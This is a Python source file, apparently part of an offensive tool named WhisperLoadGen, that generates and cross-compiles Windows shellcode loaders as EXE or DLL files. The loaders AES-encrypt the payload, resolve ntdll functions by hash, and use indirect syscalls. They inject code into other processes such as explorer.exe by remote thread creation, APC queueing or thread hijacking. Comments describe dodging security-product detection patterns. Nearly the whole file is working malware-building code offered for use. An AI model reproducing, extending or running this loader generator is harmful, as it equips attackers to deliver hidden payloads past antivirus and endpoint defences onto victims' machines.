def _crt_body(inv):
    return (
        "static int CrtInject(void) {\n"
        "    SIZE_T plainLen = 0;\n"
        "    PVOID code = StagePayload(&plainLen);\n"
        "    if (!code)\n"
        "        return 1;\n"
        + _remote_decl() +
        _open_target_proc(inv) +
        _remote_alloc_write_protect(inv) +
        "    status = " + inv("NtCreateThreadEx", "&hThread, THREAD_ALL_ACCESS, NULL, hProc, region, NULL, 0, 0, 0, 0, NULL") + ";\n"
        "    if (!NT_SUCCESS(status))\n"
        "        return 1;\n"
        "    " + inv("NtClose", "hThread") + ";\n"
        "    " + inv("NtClose", "hProc") + ";\n"
        "    return 0;\n"
        "}\n"
    )


def _apc_body(inv):
    return (
        "static int ApcInject(void) {\n"
        "    SIZE_T plainLen = 0;\n"
        "    PVOID code = StagePayload(&plainLen);\n"
        "    if (!code)\n"
        "        return 1;\n"
        + _remote_decl() +
        _open_target_proc(inv) +
        _remote_alloc_write_protect(inv) +
        "    status = " + inv("NtGetNextThread", "hProc, NULL, THREAD_ALL_ACCESS, 0, 0, &hThread") + ";\n"
        "    if (!NT_SUCCESS(status))\n"
        "        return 1;\n"
        "    status = " + inv("NtQueueApcThread", "hThread, (PIO_APC_ROUTINE)region, NULL, NULL, NULL") + ";\n"
        "    if (!NT_SUCCESS(status))\n"
        "        return 1;\n"
        "    " + inv("NtAlertThread", "hThread") + ";\n"
        "    " + inv("NtClose", "hThread") + ";\n"
        "    " + inv("NtClose", "hProc") + ";\n"
        "    return 0;\n"
        "}\n"
    )


def _hijack_body(inv):
    return (
        "static int HijackInject(void) {\n"
        "    SIZE_T plainLen = 0;\n"
        "    PVOID code = StagePayload(&plainLen);\n"
        "    if (!code)\n"
        "        return 1;\n"
        + _remote_decl() +
        "    CONTEXT ctx;\n"
        + _open_target_proc(inv) +
        "    status = " + inv("NtGetNextThread", "hProc, NULL, THREAD_ALL_ACCESS, 0, 0, &hThread") + ";\n"
        "    if (!NT_SUCCESS(status))\n"
        "        return 1;\n"
        "    " + inv("NtSuspendThread", "hThread, NULL") + ";\n"
        + _remote_alloc_write_protect(inv) +
        "    ctx.ContextFlags = CONTEXT_FULL;\n"
        "    status = " + inv("NtGetContextThread", "hThread, &ctx") + ";\n"
        "    if (!NT_SUCCESS(status))\n"
        "        return 1;\n"
        "    ctx.Rip = (DWORD64)region;\n"
        "    ctx.ContextFlags = CONTEXT_CONTROL;\n"
        "    status = " + inv("NtSetContextThread", "hThread, &ctx") + ";\n"
        "    if (!NT_SUCCESS(status))\n"
        "        return 1;\n"
        "    " + inv("NtResumeThread", "hThread, NULL") + ";\n"
        "    " + inv("NtClose", "hThread") + ";\n"
        "    " + inv("NtClose", "hProc") + ";\n"
        "    return 0;\n"
        "}\n"
    )


TECHNIQUE_BODIES = {
    "self": _self_body,
    "crt": _crt_body,
    "apc": _apc_body,
    "hijack": _hijack_body,
}


def c_wstr(s: str) -> str:
    out = []
    for ch in s:
        if ch == "\\":
            out.append("\\\\")
        elif ch == '"':
            out.append('\\"')
        elif ch == "\n":
            out.append("\\n")
        elif 32 <= ord(ch) < 127:
            out.append(ch)
        else:
            out.append("\\u%04x" % ord(ch))
    return 'L"' + "".join(out) + '"'


# ---------------------------------------------------------------------------
# Rendering
# ---------------------------------------------------------------------------


def _hash_defines(inject):
    lines = ["#define H_NTDLLDLL 0x%08X" % crc32b(b"ntdll.dll", True)]
    for name in COMMON_RTL + TECHNIQUE_APIS[inject]:
        lines.append("#define H_%s 0x%08X" % (to_token(name), crc32b(name.encode(), False)))
    return lines


def _globals(inject, use_syscalls):
    lines = []
    for name in COMMON_RTL:
        lines.append("static " + RTL_SIGS[name].replace("*)", "* p" + name + ")") + " = NULL;")
    for name in TECHNIQUE_APIS[inject]:
        if use_syscalls:
            lines.append("static ULONG ssn_" + name + " = 0;")
        else:
            lines.append("static " + _fnptr_decl(name) + " = NULL;")
    return lines


def _dec_array_bytes(data, per_line=12):
    lines = []
    for i in range(0, len(data), per_line):
        lines.append("    " + ", ".join(str(b) for b in data[i:i + per_line]))
    return "{\n" + ",\n".join(lines) + "\n}"


def _resolve_lines(inject, use_syscalls):
    lines = []
    for name in TECHNIQUE_APIS[inject]:
        token = to_token(name)
        if use_syscalls:
            lines.append("    ssn_" + name + " = GetSyscallNumber(hNtdll, H_" + token + ");")
            lines.append("    if (!ssn_" + name + ") return 1;")
        else:
            lines.append("    p" + name + " = " + _cast(name) + "ResolveByHash(hNtdll, H_" + token + ");")
            lines.append("    if (!p" + name + ") return 1;")
    return lines


def render_loader(args, payload_bytes, key, iv) -> str:
    inject = args.inject
    use_syscalls = args.syscalls
    encrypted = encrypt_payload(payload_bytes, key, iv)

    # invocation abstraction: direct calls vs indirect syscalls
    if use_syscalls:
        inv_macro = "#define INVOKE_NT(cast, ssnvar, ...) (g_Ssn = (ssnvar), (cast SyscallStub)(__VA_ARGS__))"
    else:
        inv_macro = "#define INVOKE_NT(cast, fnptr, ...) ((fnptr)(__VA_ARGS__))"

    def inv(name, args):
        var = ("ssn_" if use_syscalls else "p") + name
        return "INVOKE_NT(" + _cast(name) + ", " + var + ", " + args + ")"

    stage = _STAGE_PAYLOAD.replace("__CALL_NTALLOC__", inv("NtAllocateVirtualMemory", "(HANDLE)-1, &buf, 0, &bufSize, MEM_COMMIT | MEM_RESERVE, PAGE_RW"))

    sections = []

    sections.append("/*\n * WhisperLoadGen-generated shellcode loader (x64)\n"
                    " * AES-256-CBC + CRC32B API hashing + RW->RX (never RWX)\n */\n")
    sections.append("#include <windows.h>\n#include <winternl.h>\n#include <intrin.h>\n#include <stdint.h>\n#include <stddef.h>\n#include <stdio.h>\n")

    sections.append("\n".join(_hash_defines(inject)) + "\n")

    sections.append("/* memory protection: RW then flip to RX; never RWX */\n"
                    "#define PAGE_RW 0x04\n#define PAGE_RX 0x20\n")

    sections.append("/* byte data emitted as decimal literals to avoid hex protection patterns */\n")
    sections.append("static const unsigned char g_key[32] = " + _dec_array_bytes(key) + ";\n")
    sections.append("static const unsigned char g_iv[16]  = " + _dec_array_bytes(iv) + ";\n")
    sections.append("static const unsigned char g_enc[]   = " + _dec_array_bytes(encrypted) + ";\n")

    sections.append("\n".join(_globals(inject, use_syscalls)) + "\n")

    aes = _AES_CORE.replace("__SBOX__", _c_dec_array(SBOX)).replace("__RSBOX__", _c_dec_array(RSBOX)).replace("__RCON__", _c_dec_array(RCON))
    sections.append(aes + "\n")
    sections.append(_DECRYPT_PAYLOAD + "\n")

    sections.append(_RESOLVER + "\n")

    if use_syscalls:
        sections.append(_SYSCALL + "\n")

    sections.append(inv_macro + "\n")

    # technique body (needs WideContainsI + FindTargetPid only for remote)
    if inject != "self":
        sections.append(_WIDE_CONTAINS + "\n")
        sections.append(_find_target_code(inv, args.target) + "\n")

    sections.append(stage + "\n")
    sections.append(TECHNIQUE_BODIES[inject](inv) + "\n")

    injector = {"self": "SelfInject", "crt": "CrtInject", "apc": "ApcInject", "hijack": "HijackInject"}[inject]

    # shared resolution + injection core; exported as Run for the DLL format
    export = "__declspec(dllexport) " if args.format == "dll" else ""
    run_body = (
        export + "int Run(void) {\n"
        "    PVOID hNtdll = GetNtdllBase();\n"
        "    if (!hNtdll)\n"
        "        return 1;\n"
        "    pRtlMoveMemory = (void(NTAPI*)(PVOID, const VOID*, SIZE_T))ResolveByHash(hNtdll, H_RTLMOVEMEMORY);\n"
        "    pRtlFillMemory = (void(NTAPI*)(PVOID, SIZE_T, BYTE))ResolveByHash(hNtdll, H_RTLFILLMEMORY);\n"
        "    if (!pRtlMoveMemory || !pRtlFillMemory)\n"
        "        return 1;\n"
    )
    run_body += "\n".join(_resolve_lines(inject, use_syscalls)) + "\n"
    run_body += (
        "\n    return " + injector + "();\n"
        "}\n"
    )
    sections.append(run_body)

    if args.format == "dll":
        # rundll32.exe loader.dll,Run calls the exported Run() once; do not
        # also run from DLL_PROCESS_ATTACH, or the payload executes twice.
        sections.append(
            "BOOL WINAPI DllMain(HINSTANCE hDll, DWORD reason, LPVOID reserved) {\n"
            "    (void)hDll;\n"
            "    (void)reason;\n"
            "    (void)reserved;\n"
            "    return TRUE;\n"
            "}\n"
        )
    else:
        sections.append(
            "int main(void) {\n"
            "    return Run();\n"
            "}\n"
        )

    c_code = "\n".join(sections)

    # no-RWX self-checks (run before emitting)
    assert "PAGE_EXECUTE_READWRITE" not in c_code, "RWX constant leaked into loader.c"
    assert "0x40" not in c_code, "byte pattern 0x40 (RWX) leaked into loader.c"
    return c_code


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------


def _matrix_intro(file, rows=12, duration=2.0, fps=25):
    """Play a short digital-rain animation on *file* (TTY only).

    Writes exactly *rows* full-width frames, then blanks the reserved block so
    the help text that follows overwrites it cleanly.  Single-width ASCII
    glyphs keep the ANSI cursor math correct on any terminal width.
    """
    if not file.isatty():
        return
    width = min(shutil.get_terminal_size(fallback=(80, 24)).columns, 120)
    if width < 10:
        return
    rng = random.Random()
    head = [rng.randrange(-rows, 0) for _ in range(width)]
    speed = [rng.choice((1, 1, 2)) for _ in range(width)]
    length = [rng.randint(2, 8) for _ in range(width)]
    blank = " " * width
    file.write("\033[?25l")
    try:
        for _ in range(max(1, int(duration * fps))):
            grid = [[" "] * width for _ in range(rows)]
            for x in range(width):
                head[x] += speed[x]
                if head[x] - length[x] * speed[x] > rows:
                    head[x] = rng.randrange(-rows, 0)
                    speed[x] = rng.choice((1, 1, 2))
                    length[x] = rng.randint(2, 8)
                for k in range(length[x]):
                    y = head[x] - k * speed[x]
                    if 0 <= y < rows:
                        grid[y][x] = k == 0
            lines = []
            for y in range(rows):
                parts = []
                for x in range(width):
                    cell = grid[y][x]
                    if cell is True:
                        parts.append(_MATRIX_HEAD + rng.choice(_MATRIX_CODE))
                    elif cell is False:
                        parts.append(_MATRIX_GREEN + rng.choice(_MATRIX_CODE))
                    else:
                        parts.append(" ")
                lines.append("".join(parts) + _MATRIX_RESET)
            file.write("\n".join(lines) + "\n")
            file.write("\033[%dA" % rows)
            file.flush()
            time.sleep(1.0 / fps)
        file.write((blank + "\n") * rows)
        file.write("\033[%dA" % rows)
    finally:
        file.write("\033[?25h\033[0m")
    file.flush()


class _MatrixHelpParser(argparse.ArgumentParser):
    """ArgumentParser that runs the rain intro before --help on a TTY."""

    def print_help(self, file=None):
        if file is None:
            file = sys.stdout
        _matrix_intro(file)
        print(file=file)
        print(_matrix_help_description(), file=file)
        print(file=file)
        if file.isatty():
            time.sleep(1.5)
        super().print_help(file=file)


def _matrix_help_description():
    """Banner + tagline, colored green only when writing to a TTY."""
    if not sys.stdout.isatty():
        return MATRIX_BANNER + "\n\n" + MATRIX_TAGLINE
    return (_MATRIX_BRIGHT + MATRIX_BANNER + _MATRIX_RESET
            + "\n\n" + _MATRIX_GREEN + MATRIX_TAGLINE + _MATRIX_RESET)


def _build_parser():
    parser = _MatrixHelpParser(
        prog="whisploadgen_v1.2.1.py",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("shellcode", help="Path to raw shellcode .bin file (required).")
    parser.add_argument("--format", choices=["exe", "dll"], default="exe",
                        help="Output format: standalone executable (loader.exe) or DLL (loader.dll).")
    parser.add_argument("-o", "--out", default="./out",
                        help="Output directory for the generated loader.c / loader.exe / loader.dll.")
    parser.add_argument("--inject", choices=["self", "crt", "apc", "hijack"], default="crt",
                        help="Execution primitive: self-inject, CreateRemoteThread, QueueUserAPC, or thread-hijack.")
    parser.add_argument("--target", default="explorer.exe",
                        help="Target process image name (substring) or decimal PID for remote techniques. Ignored by --inject self.")
    parser.add_argument("--syscalls", dest="syscalls", action="store_true",
                        help="Invoke Nt* APIs via indirect syscalls (default) vs direct ntdll export calls.")
    parser.add_argument("--no-syscalls", dest="syscalls", action="store_false",
                        help="Invoke Nt* APIs via direct ntdll export calls instead of indirect syscalls.")
    parser.add_argument("--key", help="Fixed AES-256 key as 64 hex chars; default is a random per-generation key.")
    parser.add_argument("--compile", dest="compile", action="store_true",
                        help="Cross-compile with x86_64-w64-mingw32-gcc (default) vs source only.")
    parser.add_argument("--no-compile", dest="compile", action="store_false",
                        help="Emit loader.c source only; do not cross-compile.")
    parser.add_argument("-v", "--verbose", action="store_true",
                        help="Print the generated hash table and payload size to stderr.")
    parser.set_defaults(syscalls=True, compile=True)
    return parser


def main() -> int:
    args = _build_parser().parse_args()

    # read shellcode
    sc_path = Path(args.shellcode)
    if not sc_path.is_file():
        print("[!] cannot read shellcode file: " + args.shellcode, file=sys.stderr)
        return 1
    try:
        payload = sc_path.read_bytes()
    except OSError as e:
        print("[!] cannot read shellcode file: " + str(e), file=sys.stderr)
        return 1
    if not payload:
        print("[!] shellcode file is empty", file=sys.stderr)
        return 1

    # key
    if args.key:
        try:
            key = bytes.fromhex(args.key)
        except ValueError:
            print("[!] invalid key: expected 64 hex chars (32 bytes)", file=sys.stderr)
            return 1
        if len(key) != 32:
            print("[!] invalid key: expected 64 hex chars (32 bytes)", file=sys.stderr)
            return 1
    else:
        key = os.urandom(32)
    iv = os.urandom(16)

    # target validation for remote techniques
    if args.inject != "self":
        if args.target.isdigit():
            try:
                pid = int(args.target)
            except ValueError:
                pid = 0
            if pid <= 0 or pid > 0xFFFFFFFF:
                print("[!] invalid target PID", file=sys.stderr)
                return 1
        elif args.target == "":
            print("[!] invalid target", file=sys.stderr)
            return 1

    # verbose: format + hash table + payload size
    if args.verbose:
        print("[+] format: " + args.format, file=sys.stderr)
        for line in _hash_defines(args.inject):
            print(line, file=sys.stderr)
        enc_len = 4 + 16 * ((len(payload) + 15) // 16)
        print("[+] payload %d bytes plaintext -> %d bytes g_enc" % (len(payload), enc_len), file=sys.stderr)

    c_code = render_loader(args, payload, key, iv)

    out_dir = Path(args.out)
    out_dir.mkdir(parents=True, exist_ok=True)
    c_path = out_dir / "loader.c"
    c_path.write_text(c_code, encoding="utf-8")
    print("[+] wrote " + str(c_path))

    if args.compile:
        out_path = out_dir / ("loader.dll" if args.format == "dll" else "loader.exe")
        cmd = ["x86_64-w64-mingw32-gcc", "-O2", "-s"]
        if args.format == "dll":
            cmd.append("-shared")
        cmd += ["-o", str(out_path), str(c_path)]
        try:
            proc = subprocess.run(cmd, capture_output=True, text=True)
        except OSError as e:
            print("[!] x86_64-w64-mingw32-gcc not found (" + str(e) + "); loader.c was written", file=sys.stderr)
            return 1
        if proc.returncode != 0:
            tail = "\n".join(proc.stderr.splitlines()[-10:])
            print("[!] cross-compile failed:\n" + tail, file=sys.stderr)
            return 1
        print("[+] compiled " + str(out_path))

    return 0


if __name__ == "__main__":
    sys.exit(main())
